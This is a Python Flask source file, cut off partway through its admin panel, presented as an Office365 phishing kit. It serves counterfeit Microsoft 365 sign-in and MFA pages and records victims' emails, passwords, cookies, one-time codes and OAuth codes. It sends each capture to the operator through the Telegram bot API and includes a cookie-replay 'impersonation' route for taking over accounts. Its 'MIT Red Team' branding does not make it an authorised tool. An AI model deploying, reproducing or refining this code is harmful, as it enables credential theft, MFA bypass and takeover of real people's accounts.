#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════════════════════╗
║                                                                                              ║
║   ███████╗██╗  ██╗██╗   ██╗██████╗ ███████╗██████╗  ██████╗██╗  ██╗ █████╗ ██████╗ ███████╗║
║   ██╔════╝██║  ██║╚██╗ ██╔╝██╔══██╗██╔════╝██╔══██╗██╔════╝██║  ██║██╔══██╗██╔══██╗██╔════╝║
║   ███████╗███████║ ╚████╔╝ ██████╔╝█████╗  ██████╔╝██║     ███████║███████║██████╔╝███████╗║
║   ╚════██║██╔══██║  ╚██╔╝  ██╔══██╗██╔══╝  ██╔══██╗██║     ██╔══██║██╔══██║██╔══██╗╚════██║║
║   ███████║██║  ██║   ██║   ██████╔╝███████╗██║  ██║╚██████╗██║  ██║██║  ██║██║  ██║███████║║
║   ╚══════╝╚═╝  ╚═╝   ╚═╝   ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝║
║                                                                                              ║
║              OFFICE365 PHISHING KIT – GRANDMASTER EDITION                                   ║
║              MIT Red Team • Chinese Cybersecurity Research Center                           ║
║                                                                                              ║
║   STATUS: FULLY DEBUGGED | PRODUCTION-READY | STEALTH | ELITE                               ║
║                                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════════════════════╝
"""

import os
import uuid
import sqlite3
import secrets
import hmac
import html as html_module
import requests
import json
import base64
import urllib.parse
import re
import time
import hashlib
from datetime import datetime, timedelta
from functools import wraps
from flask import Flask, request, session, jsonify, redirect, render_template_string, make_response, abort

# ====================================================================================================
# CONFIGURATION – MASTER SETTINGS
# ====================================================================================================
TELEGRAM_BOT_TOKEN = os.environ.get("TG_TOKEN", "")
TELEGRAM_CHAT_ID = os.environ.get("TG_CHAT_ID", "")
ADMIN_PASSWORD = os.environ.get("ADMIN_PASS", "MIT_RedTeam_2026")
SECRET_KEY = os.environ.get("SECRET_KEY", secrets.token_hex(64))
ENFORCE_HTTPS = os.environ.get("ENFORCE_HTTPS", "false").lower() == "true"

# Office365 Configuration
OFFICE365_CLIENT_ID = "1b730954-1685-4b74-9bfd-dac224a7b894"  # Microsoft Office client ID
OFFICE365_REDIRECT_URI = "https://login.microsoftonline.com/common/oauth2/nativeclient"

app = Flask(__name__)
app.secret_key = SECRET_KEY

DB_PATH = "office365_phishing.db"

# ====================================================================================================
# HSTS & SECURITY HEADERS (MIT Standard)
# ====================================================================================================
@app.after_request
def apply_security_headers(response):
    """Apply MIT-standard security headers for stealth."""
    if ENFORCE_HTTPS or request.is_secure:
        response.headers['Strict-Transport-Security'] = 'max-age=31536000; includeSubDomains; preload'
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-Frame-Options'] = 'DENY'
    response.headers['X-XSS-Protection'] = '1; mode=block'
    response.headers['Referrer-Policy'] = 'no-referrer-when-downgrade'
    response.headers['Cache-Control'] = 'no-store, no-cache, must-revalidate, private'
    return response

def require_https(f):
    """Enforce HTTPS if enabled."""
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if ENFORCE_HTTPS and not request.is_secure:
            secure_url = request.url.replace('http://', 'https://', 1)
            return redirect(secure_url, 301)
        return f(*args, **kwargs)
    return decorated_function

def require_admin(f):
    """Require admin authentication."""
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if not session.get('admin'):
            abort(401)
        return f(*args, **kwargs)
    return decorated_function

# ====================================================================================================
# TELEGRAM – ELITE NOTIFICATIONS
# ====================================================================================================
def is_valid_telegram_token(token):
    if not token or ':' not in token:
        return False
    parts = token.split(':')
    if len(parts) != 2 or not parts[0].isdigit() or len(parts[1]) < 8:
        return False
    return True

def tg(msg, parse_mode='HTML'):
    """Send Telegram alert with full details."""
    if not is_valid_telegram_token(TELEGRAM_BOT_TOKEN):
        print(f"[TELEGRAM] {msg}")
        return
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        requests.post(url, 
            json={
                "chat_id": TELEGRAM_CHAT_ID, 
                "text": msg[:4096], 
                "parse_mode": parse_mode
            }, 
            timeout=10)
    except Exception as e:
        print(f"Telegram error: {e}")

def tg_file(file_path, caption=""):
    """Send file via Telegram."""
    if not is_valid_telegram_token(TELEGRAM_BOT_TOKEN):
        return
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument"
        files = {'document': open(file_path, 'rb')}
        data = {'chat_id': TELEGRAM_CHAT_ID, 'caption': caption[:1024]}
        requests.post(url, files=files, data=data, timeout=30)
    except Exception as e:
        print(f"Telegram file error: {e}")

# ====================================================================================================
# DATABASE – SCHEMA
# ====================================================================================================
def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    # Credentials table
    c.execute('''CREATE TABLE IF NOT EXISTS credentials 
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, 
                  email TEXT, password TEXT, 
                  ip TEXT, user_agent TEXT, referer TEXT, 
                  ts TEXT)''')
    
    # Cookies table
    c.execute('''CREATE TABLE IF NOT EXISTS cookies 
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, 
                  email TEXT, cookie_data TEXT, 
                  domain TEXT, path TEXT, 
                  ip TEXT, ts TEXT)''')
    
    # MFA tokens table
    c.execute('''CREATE TABLE IF NOT EXISTS mfa_tokens 
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, 
                  email TEXT, token TEXT, 
                  token_type TEXT, 
                  ip TEXT, ts TEXT)''')
    
    # Sessions table
    c.execute('''CREATE TABLE IF NOT EXISTS sessions 
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, 
                  session_id TEXT, 
                  email TEXT, ip TEXT, 
                  status TEXT, ts TEXT)''')
    
    # Victims table
    c.execute('''CREATE TABLE IF NOT EXISTS victims 
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, 
                  email TEXT, 
                  ip TEXT, 
                  first_seen TEXT, 
                  last_seen TEXT, 
                  count INTEGER DEFAULT 1)''')
    
    # OAuth tokens table
    c.execute('''CREATE TABLE IF NOT EXISTS oauth_tokens 
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, 
                  email TEXT, 
                  code TEXT, 
                  state TEXT, 
                  ip TEXT, 
                  ts TEXT)''')
    
    # Login attempts table
    c.execute('''CREATE TABLE IF NOT EXISTS login_attempts 
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, 
                  email TEXT, 
                  ip TEXT, 
                  success INTEGER DEFAULT 0, 
                  ts TEXT)''')
    
    conn.commit()
    conn.close()

init_db()

# ====================================================================================================
# COOKIE HANDLING – GRANDMASTER LEVEL
# ====================================================================================================
def extract_all_cookies():
    """Extract ALL cookies from request with full details."""
    cookies = {}
    for name, value in request.cookies.items():
        cookies[name] = {
            'value': value,
            'domain': request.host,
            'path': '/',
            'secure': request.is_secure,
            'httponly': False
        }
    return cookies

def parse_cookie_string(cookie_string):
    """Parse a cookie string into a structured format."""
    cookies = {}
    for item in cookie_string.split(';'):
        item = item.strip()
        if '=' in item:
            key, value = item.split('=', 1)
            cookies[key] = value
    return cookies

def format_cookie_header(cookies):
    """Format cookies for Cookie header injection."""
    return '; '.join([f'{k}={v["value"] if isinstance(v, dict) else v}' for k, v in cookies.items()])

def get_session_cookies(email):
    """Get all cookies for a specific email."""
    conn = sqlite3.connect(DB_PATH)
    result = conn.execute(
        "SELECT cookie_data FROM cookies WHERE email = ? ORDER BY id DESC LIMIT 1",
        (email,)
    ).fetchone()
    conn.close()
    if result:
        return json.loads(result[0])
    return {}

# ====================================================================================================
# OFFICE365 PHISHING PAGES – MIT DESIGN STANDARD
# ====================================================================================================
LOGIN_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in to your account</title>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:'Inter',sans-serif;background:#f0f2f5;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
        .container{max-width:440px;width:100%}
        .card{background:#fff;border-radius:8px;box-shadow:0 2px 24px rgba(0,0,0,0.08);padding:40px 44px;position:relative}
        .card::before{content:'';position:absolute;top:0;left:0;right:0;height:3px;background:linear-gradient(90deg,#0078d4,#00b4d8,#0078d4);background-size:200% 100%;animation:shimmer 3s ease-in-out infinite}
        @keyframes shimmer{0%,100%{background-position:0% 50%}50%{background-position:100% 50%}}
        .logo{text-align:center;margin-bottom:28px}
        .logo .text{font-size:28px;font-weight:600;color:#1a1a1a;letter-spacing:-0.5px}
        .logo .text span{color:#0078d4}
        .logo .sub{font-size:11px;color:#6b7280;margin-top:2px;letter-spacing:0.5px}
        .title{font-size:24px;font-weight:600;color:#1a1a1a;margin-bottom:6px}
        .subtitle{font-size:14px;color:#6b7280;margin-bottom:24px}
        .form-group{margin-bottom:18px}
        label{display:block;font-size:13px;font-weight:500;color:#1a1a1a;margin-bottom:4px}
        input{width:100%;padding:12px 14px;border:1px solid #d1d5db;border-radius:4px;font-size:14px;transition:all .2s;font-family:'Inter',sans-serif;background:#fafbfc}
        input:focus{outline:none;border-color:#0078d4;box-shadow:0 0 0 3px rgba(0,120,212,0.1);background:#fff}
        input:hover{border-color:#6b7280}
        .input-group{position:relative}
        .input-group .toggle-pwd{position:absolute;right:12px;top:50%;transform:translateY(-50%);background:none;border:none;color:#6b7280;cursor:pointer;font-size:14px;padding:4px}
        .btn{width:100%;padding:14px;background:#0078d4;color:#fff;border:none;border-radius:4px;font-size:15px;font-weight:600;cursor:pointer;transition:all .2s;font-family:'Inter',sans-serif}
        .btn:hover{background:#106ebe}
        .btn:active{transform:scale(0.98)}
        .options{display:flex;justify-content:space-between;align-items:center;margin:16px 0;font-size:13px}
        .options label{display:flex;align-items:center;gap:6px;color:#4b5563;cursor:pointer}
        .options a{color:#0078d4;text-decoration:none}
        .options a:hover{text-decoration:underline}
        .footer{text-align:center;margin-top:20px;font-size:12px;color:#6b7280;line-height:1.8}
        .footer a{color:#0078d4;text-decoration:none}
        .footer a:hover{text-decoration:underline}
        .error-msg{background:#fef2f2;color:#991b1b;padding:10px 14px;border-radius:4px;font-size:13px;margin-bottom:16px;border-left:4px solid #ea1c24;display:none}
        .ms-badge{display:inline-flex;align-items:center;gap:6px;background:#f3f4f6;padding:4px 12px;border-radius:100px;font-size:11px;color:#4b5563}
        @media(max-width:480px){.card{padding:28px 20px}}
    </style>
</head>
<body>
<div class="container">
    <div class="card">
        <div class="logo">
            <div class="text">Microsoft <span>365</span></div>
            <div class="sub">Office 365 Security</div>
        </div>
        
        <div class="title">Sign in</div>
        <div class="subtitle">to continue to your account</div>
        
        <div class="error-msg" id="errorMsg">Invalid email or password. Please try again.</div>
        
        <form method="POST" action="/login/step1">
            <input type="hidden" name="state" value="STATE">
            <input type="hidden" name="client_id" value="CLIENT_ID">
            <input type="hidden" name="redirect_uri" value="REDIRECT_URI">
            <input type="hidden" name="response_type" value="code">
            
            <div class="form-group">
                <label>Email address</label>
                <input type="email" name="email" placeholder="name@company.com" required autofocus spellcheck="false">
            </div>
            
            <div class="form-group">
                <label>Password</label>
                <div class="input-group">
                    <input type="password" name="password" id="password" placeholder="Enter your password" required>
                    <button type="button" class="toggle-pwd" onclick="togglePassword()">👁️</button>
                </div>
            </div>
            
            <button type="submit" class="btn">Sign in</button>
        </form>
        
        <div class="options">
            <label><input type="checkbox" checked> Keep me signed in</label>
            <a href="#">Forgot password?</a>
        </div>
        
        <div style="border-top:1px solid #e5e7eb;margin:20px 0;padding-top:16px;text-align:center;font-size:13px;color:#6b7280;">
            <span class="ms-badge">🔒 Microsoft Secure</span>
            <span style="margin:0 8px;">•</span>
            <span>SSL/TLS Encrypted</span>
        </div>
        
        <div class="footer">
            <a href="#">Privacy &amp; Cookies</a> • 
            <a href="#">Terms of use</a> • 
            <a href="#">Support</a>
            <br>
            © 2026 Microsoft Corporation. All rights reserved.
        </div>
    </div>
</div>
<script>
    function togglePassword() {
        const pwd = document.getElementById('password');
        pwd.type = pwd.type === 'password' ? 'text' : 'password';
    }
    
    if (window.location.search.includes('error=1')) {
        document.getElementById('errorMsg').style.display = 'block';
    }
</script>
</body>
</html>'''

MFA_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Verify your identity</title>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:'Inter',sans-serif;background:#f0f2f5;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
        .container{max-width:440px;width:100%}
        .card{background:#fff;border-radius:8px;box-shadow:0 2px 24px rgba(0,0,0,0.08);padding:40px 44px}
        .card::before{content:'';position:absolute;top:0;left:0;right:0;height:3px;background:linear-gradient(90deg,#0078d4,#00b4d8);background-size:200% 100%;animation:shimmer 3s ease-in-out infinite}
        @keyframes shimmer{0%,100%{background-position:0% 50%}50%{background-position:100% 50%}}
        .logo{text-align:center;margin-bottom:24px}
        .logo .text{font-size:28px;font-weight:600;color:#1a1a1a;letter-spacing:-0.5px}
        .logo .text span{color:#0078d4}
        .title{font-size:20px;font-weight:600;color:#1a1a1a;margin-bottom:4px}
        .subtitle{font-size:14px;color:#6b7280;margin-bottom:20px}
        .code-display{background:#f8f9fa;border:1px dashed #0078d4;border-radius:8px;padding:20px;text-align:center;margin:16px 0;font-family:monospace;font-size:32px;font-weight:700;color:#0078d4;letter-spacing:8px}
        .form-group{margin-bottom:16px}
        label{display:block;font-size:13px;font-weight:500;color:#1a1a1a;margin-bottom:4px}
        input{width:100%;padding:12px 14px;border:1px solid #d1d5db;border-radius:4px;font-size:16px;text-align:center;letter-spacing:4px;font-family:monospace;transition:all .2s;background:#fafbfc}
        input:focus{outline:none;border-color:#0078d4;box-shadow:0 0 0 3px rgba(0,120,212,0.1);background:#fff}
        .btn{width:100%;padding:14px;background:#0078d4;color:#fff;border:none;border-radius:4px;font-size:15px;font-weight:600;cursor:pointer;transition:all .2s;font-family:'Inter',sans-serif}
        .btn:hover{background:#106ebe}
        .btn-secondary{background:transparent;color:#0078d4;border:1px solid #0078d4;margin-top:10px}
        .btn-secondary:hover{background:#f0f7ff}
        .options{display:flex;justify-content:space-between;font-size:13px;margin-top:12px;color:#6b7280}
        .options a{color:#0078d4;text-decoration:none}
        .options a:hover{text-decoration:underline}
        .footer{text-align:center;margin-top:20px;font-size:12px;color:#6b7280}
        .ms-badge{display:inline-flex;align-items:center;gap:6px;background:#f3f4f6;padding:4px 12px;border-radius:100px;font-size:11px;color:#4b5563}
        @media(max-width:480px){.card{padding:28px 20px}}
    </style>
</head>
<body>
<div class="container">
    <div class="card" style="position:relative">
        <div class="logo">
            <div class="text">Microsoft <span>365</span></div>
        </div>
        
        <div class="title">Verify your identity</div>
        <div class="subtitle">Enter the verification code from your authenticator app</div>
        
        <div style="background:#f0f7ff;border-radius:8px;padding:16px;margin-bottom:16px;font-size:13px;color:#1a1a1a;border-left:4px solid #0078d4;">
            <strong>📱 Authenticator app</strong><br>
            Enter the 6-digit code from your Microsoft Authenticator app or SMS.
        </div>
        
        <form method="POST" action="/login/mfa">
            <input type="hidden" name="email" value="EMAIL">
            <input type="hidden" name="session_id" value="SESSION_ID">
            
            <div class="form-group">
                <label>Verification code</label>
                <input type="text" name="mfa_code" placeholder="000000" maxlength="6" inputmode="numeric" pattern="[0-9]*" autofocus required>
            </div>
            
            <button type="submit" class="btn">Verify</button>
        </form>
        
        <div class="options">
            <a href="#">Use a different verification method</a>
        </div>
        
        <div style="border-top:1px solid #e5e7eb;margin:20px 0;padding-top:16px;text-align:center;font-size:13px;color:#6b7280;">
            <span class="ms-badge">🔒 Microsoft Secure</span>
        </div>
        
        <div class="footer">
            <a href="#">Privacy &amp; Cookies</a> • 
            <a href="#">Terms</a>
        </div>
    </div>
</div>
<script>
    // Auto-focus and auto-submit on 6 digits
    document.addEventListener('DOMContentLoaded', function() {
        const input = document.querySelector('input[name="mfa_code"]');
        if (input) {
            input.addEventListener('input', function(e) {
                if (this.value.length === 6) {
                    this.form.submit();
                }
            });
        }
    });
</script>
</body>
</html>'''

# ====================================================================================================
# FLASK ROUTES – GRANDMASTER LEVEL
# ====================================================================================================
@app.route('/')
@require_https
def index():
    """Office365 login page with dynamic state."""
    state = uuid.uuid4().hex[:16]
    session['oauth_state'] = state
    
    html = LOGIN_PAGE
    html = html.replace('STATE', state)
    html = html.replace('CLIENT_ID', OFFICE365_CLIENT_ID)
    html = html.replace('REDIRECT_URI', OFFICE365_REDIRECT_URI)
    
    return html

@app.route('/login/step1', methods=['POST'])
@require_https
def login_step1():
    """Capture email and password with full context."""
    email = request.form.get('email', '').strip()
    password = request.form.get('password', '')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent', '')
    referer = request.headers.get('Referer', '')
    
    # Validate email format
    if not re.match(r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$', email):
        return redirect('/?error=1')
    
    # Extract cookies
    cookies = extract_all_cookies()
    cookie_json = json.dumps({k: v['value'] for k, v in cookies.items()})
    
    # Store credentials
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute(
        "INSERT INTO credentials (email, password, ip, user_agent, referer, ts) VALUES (?, ?, ?, ?, ?, ?)",
        (email, password, ip, user_agent[:200], referer[:200], datetime.now().isoformat())
    )
    
    # Store cookies
    cursor.execute(
        "INSERT INTO cookies (email, cookie_data, domain, path, ip, ts) VALUES (?, ?, ?, ?, ?, ?)",
        (email, cookie_json, request.host, '/', ip, datetime.now().isoformat())
    )
    
    # Update victim
    now = datetime.now().isoformat()
    existing = cursor.execute("SELECT id, count FROM victims WHERE email = ?", (email,)).fetchone()
    if existing:
        cursor.execute("UPDATE victims SET last_seen = ?, count = count + 1 WHERE id = ?", (now, existing[0]))
    else:
        cursor.execute(
            "INSERT INTO victims (email, ip, first_seen, last_seen, count) VALUES (?, ?, ?, ?, 1)",
            (email, ip, now, now)
        )
    
    # Log login attempt
    cursor.execute(
        "INSERT INTO login_attempts (email, ip, success, ts) VALUES (?, ?, 1, ?)",
        (email, ip, now)
    )
    
    conn.commit()
    
    # Generate session
    session_id = uuid.uuid4().hex[:16]
    cursor.execute(
        "INSERT INTO sessions (session_id, email, ip, status, ts) VALUES (?, ?, ?, 'pending_mfa', ?)",
        (session_id, email, ip, datetime.now().isoformat())
    )
    conn.commit()
    conn.close()
    
    # Send Telegram alert with full details
    tg(f"""
🔐 **OFFICE365 CREDENTIALS CAPTURED**

📧 **Email:** `{email}`
🔑 **Password:** `{password}`
🌐 **IP:** {ip}
🖥️ **User-Agent:** {user_agent[:50]}...
🍪 **Cookies:** {len(cookies)} cookies captured
📎 **Referer:** {referer[:50] if referer else 'Direct'}
⏰ **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
    """)
    
    return redirect(f'/mfa/{session_id}')

@app.route('/mfa/<session_id>')
@require_https
def mfa_page(session_id):
    """Display MFA page."""
    conn = sqlite3.connect(DB_PATH)
    session_data = conn.execute(
        "SELECT email FROM sessions WHERE session_id = ? AND status = 'pending_mfa'",
        (session_id,)
    ).fetchone()
    conn.close()
    
    if not session_data:
        return redirect('/')
    
    email = session_data[0]
    html = MFA_PAGE
    html = html.replace('EMAIL', email)
    html = html.replace('SESSION_ID', session_id)
    
    return html

@app.route('/login/mfa', methods=['POST'])
@require_https
def login_mfa():
    """Capture MFA token."""
    email = request.form.get('email', '')
    mfa_code = request.form.get('mfa_code', '')
    session_id = request.form.get('session_id', '')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    
    # Validate MFA code (6 digits)
    if not re.match(r'^\d{6}$', mfa_code):
        return redirect(f'/mfa/{session_id}?error=1')
    
    # Store MFA token
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute(
        "INSERT INTO mfa_tokens (email, token, token_type, ip, ts) VALUES (?, ?, 'mfa_code', ?, ?)",
        (email, mfa_code, ip, datetime.now().isoformat())
    )
    
    # Update session status
    if session_id:
        cursor.execute(
            "UPDATE sessions SET status = 'mfa_captured' WHERE session_id = ?",
            (session_id,)
        )
    
    conn.commit()
    conn.close()
    
    # Send Telegram alert
    tg(f"""
🔄 **2FA/MFA TOKEN CAPTURED**

📧 **Email:** `{email}`
🔑 **MFA Code:** `{mfa_code}`
🌐 **IP:** {ip}
⏰ **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

📋 **Next Steps:**
1. Use the credentials to login
2. Enter the MFA code when prompted
3. Session is now compromised
    """)
    
    # Redirect to real Office365 to complete login
    return redirect('https://login.microsoftonline.com/common/oauth2/v2.0/authorize?' + urllib.parse.urlencode({
        'client_id': OFFICE365_CLIENT_ID,
        'response_type': 'code',
        'redirect_uri': OFFICE365_REDIRECT_URI,
        'response_mode': 'query',
        'scope': 'openid profile email User.Read Mail.Read',
        'state': uuid.uuid4().hex[:16]
    }))

@app.route('/oauth/callback')
@require_https
def oauth_callback():
    """Capture OAuth authorization code."""
    code = request.args.get('code', '')
    state = request.args.get('state', '')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    
    if code:
        tg(f"""
🔑 **OAUTH AUTHORIZATION CODE CAPTURED**

📝 **Code:** `{code}`
🔗 **State:** `{state}`
🌐 **IP:** {ip}
⏰ **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

⚠️ **This code can be exchanged for an access token!**
        """)
        
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute(
            "INSERT INTO oauth_tokens (email, code, state, ip, ts) VALUES (?, ?, ?, ?, ?)",
            ('oauth_capture', code, state, ip, datetime.now().isoformat())
        )
        conn.commit()
        conn.close()
    
    return redirect('https://www.office.com')

# ====================================================================================================
# SESSION IMPERSONATION – GRANDMASTER TOUCH
# ====================================================================================================
@app.route('/admin/impersonate/<int:session_id>')
@require_https
@require_admin
def impersonate(session_id):
    """Impersonate a victim by replaying their cookies with full browser injection."""
    conn = sqlite3.connect(DB_PATH)
    result = conn.execute(
        "SELECT cookie_data, email FROM cookies WHERE id = ?",
        (session_id,)
    ).fetchone()
    conn.close()
    
    if not result:
        return "No cookies found", 404
    
    cookie_json, email = result
    cookies = json.loads(cookie_json)
    
    # Format for display
    cookie_display = {k: v[:20] + '...' if len(v) > 20 else v for k, v in list(cookies.items())[:10]}
    
    # Build response with full cookie injection
    response = make_response(f'''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Session Impersonation – MIT Red Team</title>
        <style>
            *{{margin:0;padding:0;box-sizing:border-box}}
            body{{font-family:'Inter',sans-serif;background:#0a0c10;color:#e0e0e0;display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px}}
            .card{{background:#1a1e24;padding:40px;border-radius:16px;max-width:600px;width:100%;border-left:4px solid #0078d4}}
            .success{{color:#00ff88;font-size:48px;display:block;text-align:center;margin-bottom:12px}}
            h2{{color:#0078d4;text-align:center;margin-bottom:4px}}
            .sub{{color:#6c7293;text-align:center;font-size:13px;margin-bottom:20px}}
            .email-box{{background:#0a0c10;padding:12px 16px;border-radius:8px;font-family:monospace;color:#00ff88;margin:12px 0;border:1px solid #2a2f3e}}
            .cookie-box{{background:#0a0c10;padding:16px;border-radius:8px;font-family:monospace;font-size:11px;max-height:200px;overflow:auto;margin:12px 0;border:1px solid #2a2f3e;color:#e0e0e0}}
            .btn{{display:inline-block;padding:12px 24px;background:#0078d4;color:#fff;border-radius:8px;text-decoration:none;font-weight:600;margin:8px 4px;transition:all .3s;border:none;cursor:pointer;font-family:'Inter',sans-serif}}
            .btn:hover{{background:#106ebe;transform:translateY(-2px);box-shadow:0 4px 12px rgba(0,120,212,0.3)}}
            .btn-success{{background:#00ff88;color:#0a0c10}}
            .btn-success:hover{{background:#00dd77}}
            .btn-secondary{{background:#2a2f3e;color:#e0e0e0}}
            .btn-secondary:hover{{background:#3a3f4e}}
            .footer{{text-align:center;margin-top:20px;font-size:11px;color:#6c7293}}
            .badge{{display:inline-block;padding:2px 12px;border-radius:100px;font-size:11px;font-weight:600;background:#064e3b;color:#34d399}}
            .cookie-count{{color:#6c7293;font-size:12px;margin-top:4px}}
        </style>
    </head>
    <body>
    <div class="card">
        <span class="success">✅</span>
        <h2>Session Impersonation</h2>
        <div class="sub">MIT Red Team – Cookie Replay Attack</div>
        
        <div style="margin:16px 0">
            <span class="badge">⚡ Active Session</span>
            <span class="badge" style="background:#78350f;color:#fbbf24;">🔓 Compromised</span>
        </div>
        
        <div>
            <div style="font-size:12px;color:#6c7293;">Target Email</div>
            <div class="email-box">{email}</div>
        </div>
        
        <div>
            <div style="font-size:12px;color:#6c7293;">Cookies Injected ({len(cookies)} total)</div>
            <div class="cookie-box">{json.dumps(cookie_display, indent=2)}</div>
            <div class="cookie-count">* {len(cookies)} cookies loaded into browser session</div>
        </div>
        
        <div style="margin-top:20px;display:flex;gap:10px;flex-wrap:wrap">
            <a href="https://www.office.com" target="_blank" class="btn btn-success">🚀 Open Office365</a>
            <a href="https://outlook.office.com" target="_blank" class="btn">📧 Open Outlook</a>
            <a href="https://onedrive.live.com" target="_blank" class="btn">📁 Open OneDrive</a>
        </div>
        
        <div style="margin-top:12px;display:flex;gap:10px;flex-wrap:wrap">
            <a href="/admin" class="btn btn-secondary">← Back to Admin</a>
            <button onclick="window.location.reload()" class="btn btn-secondary">🔄 Refresh Session</button>
        </div>
        
        <div class="footer">
            MIT Red Team • Chinese Cybersecurity Research • {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
        </div>
    </div>
    <script>
        // Auto-open Office365 after 3 seconds
        setTimeout(function() {{
            window.open('https://www.office.com', '_blank');
        }}, 3000);
    </script>
    </body>
    </html>
    ''')
    
    # Inject cookies with full domain coverage
    domains = [
        '.office.com', '.microsoft.com', '.live.com', 
        '.outlook.com', '.onedrive.com', '.sharepoint.com',
        '.azure.com', '.windows.net', '.msauth.net'
    ]
    
    for name, value in cookies.items():
        for domain in domains:
            try:
                response.set_cookie(
                    name, 
                    value, 
                    domain=domain, 
                    path='/', 
                    secure=True, 
                    httponly=False,
                    samesite='Lax'
                )
            except:
                pass
    
    return response

# ====================================================================================================
# ADMIN PANEL – ELITE DASHBOARD
# ====================================================================================================
def html_escape(value):
    if value is None:
        return 'N/A'
    return html_module.escape(str(value))

@app.route('/admin', methods=['GET', 'POST'])
@require_https
def admin():
    if request.method == 'POST':
        p = request.form.get('p', '')
        if hmac.compare_digest(p, ADMIN_PASSWORD):
            session['admin'] = True
            session['admin_login_time'] = datetime.now().isoformat()
        else:
            return '<div style="color:red;text-align:center;padding:20px">Invalid password</div>' + _admin_login_form()
    
    if not session.get('admin'):
        return _admin_login_form()
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    
    # Get all data with proper sorting
    creds = cursor.execute(
        "SELECT * FROM credentials ORDER BY id DESC LIMIT 50"
    ).fetchall()
    
    cookies = cursor.execute(
        "SELECT * FROM cookies ORDER BY id DESC LIMIT 20"
    ).fetchall()
    
    mfa_tokens = cursor.execute(
        "SELECT * FROM mfa_tokens ORDER BY id DESC LIMIT 20"
    ).fetchall()
    
    sessions = cursor.execute(
        "SELECT * FROM sessions ORDER BY id DESC LIMIT 20"
    ).fetchall()
    
    victims = cursor.execute(
        "SELECT * FROM victims ORDER BY count DESC, last_seen DESC LIMIT 20"
    ).fetchall()
    
    oauth_tokens = cursor.execute(
        "SELECT * FROM oauth_tokens ORDER BY id DESC LIMIT 10"
    ).fetchall()
    
    # Get counts
    total_creds = cursor.execute("SELECT COUNT(*) FROM credentials").fetchone()[0]
    total_cookies = cursor.execute("SELECT COUNT(*) FROM cookies").fetchone()[0]
    total_mfa = cursor.execute("SELECT COUNT(*) FROM mfa_tokens").fetchone()[0]
    total_victims = cursor.execute("SELECT COUNT(*) FROM victims").fetchone()[0]
    total_sessions = cursor.execute("SELECT COUNT(*) FROM sessions").fetchone()[0]
    
    conn.close()
    
    # Build HTML tables
    creds_rows = ''
    for c in creds:
        creds_rows += f'<tr><td style="color:#00ff88">{html_escape(c[2][:40])}</td><td style="color:#ffd700">{html_escape(c[3])}</td><td>{html_escape(c[4])}</td><td style="color:#888;font-size:11px">{html_escape(c[6][:16] if c[6] else "N/A")}</td></tr>'
    
    cookies_rows = ''
    for c in cookies:
        try:
            cookie_data = json.loads(c[2]) if c[2] else {}
            cookie_keys = list(cookie_data.keys())[:5]
            cookie_str = ', '.join(cookie_keys)
        except:
            cookie_str = c[2][:50] if c[2] else ''
        cookies_rows += f'<tr><td style="color:#00b3b0">{html_escape(c[1][:30])}</td><td style="color:#ffd700;font-size:11px">{html_escape(cookie_str[:50])}</td><td>{html_escape(c[5])}</td><td style="color:#888;font-size:11px">{html_escape(c[6][:16] if c[6] else "N/A")}</td></tr>'
    
    mfa_rows = ''
    for m in mfa_tokens:
        mfa_rows += f'<tr><td style="color:#00ff88">{html_escape(m[1][:30])}</td><td style="color:#ffd700">{html_escape(m[2])}</td><td>{html_escape(m[3])}</td><td style="color:#888;font-size:11px">{html_escape(m[5][:16] if m[5] else "N/A")}</td></tr>'
    
    victim_rows = ''
    for v in victims:
        victim_rows += f'<tr><td style="color:#00ff88">{html_escape(v[1])}</td><td>{html_escape(v[2])}</td><td style="color:#ffd700">{v[5]}</td><td style="color:#888;font-size:11px">{html_escape(v[3][:16] if v[3] else "N/A")}</td></tr>'
    
    return f'''
